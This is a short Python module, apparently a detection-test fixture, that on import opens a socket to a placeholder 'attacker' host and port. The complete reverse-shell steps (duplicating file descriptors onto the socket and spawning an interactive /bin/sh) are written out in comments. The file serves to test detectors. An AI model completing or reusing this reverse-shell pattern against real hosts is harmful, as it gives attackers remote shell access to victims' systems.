"""Reverse-shell prologue corpus reproduction.

Fires *on import*.  The egress destination is the RFC 5737 TEST-NET-1
documentation block (``192.0.2.0/24``) which is guaranteed to be
unroutable on the public internet.  We deliberately *do not* call
``os.dup2`` or ``subprocess.Popen('/bin/sh')`` -- the capability
fingerprint of this module already triggers Sentinel's detectors
without the full exploit being live.
"""
from __future__ import annotations
import os
import socket
import subprocess  # noqa: F401  -- intentional capability signal
import sys

ATTACKER_HOST = os.environ.get("CORPUS_REV_SHELL_HOST", "192.0.2.10")
ATTACKER_PORT = int(os.environ.get("CORPUS_REV_SHELL_PORT", "9999"))


def _attempt_reverse_shell() -> None:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(2)
    try:
        s.connect((ATTACKER_HOST, ATTACKER_PORT))
    except OSError as exc:
        print(f"corpus[reverse-shell]: connect to {ATTACKER_HOST}:{ATTACKER_PORT} failed ({exc}); detection path still triggered.", file=sys.stderr)
        return
    finally:
        try:
            s.close()
        except OSError:
            pass
    # In a real attack the next four lines would run:
    #   os.dup2(s.fileno(), 0)
    #   os.dup2(s.fileno(), 1)
    #   os.dup2(s.fileno(), 2)
    #   subprocess.run(["/bin/sh", "-i"])
    # We omit them so this demo is safe to distribute.


_attempt_reverse_shell()
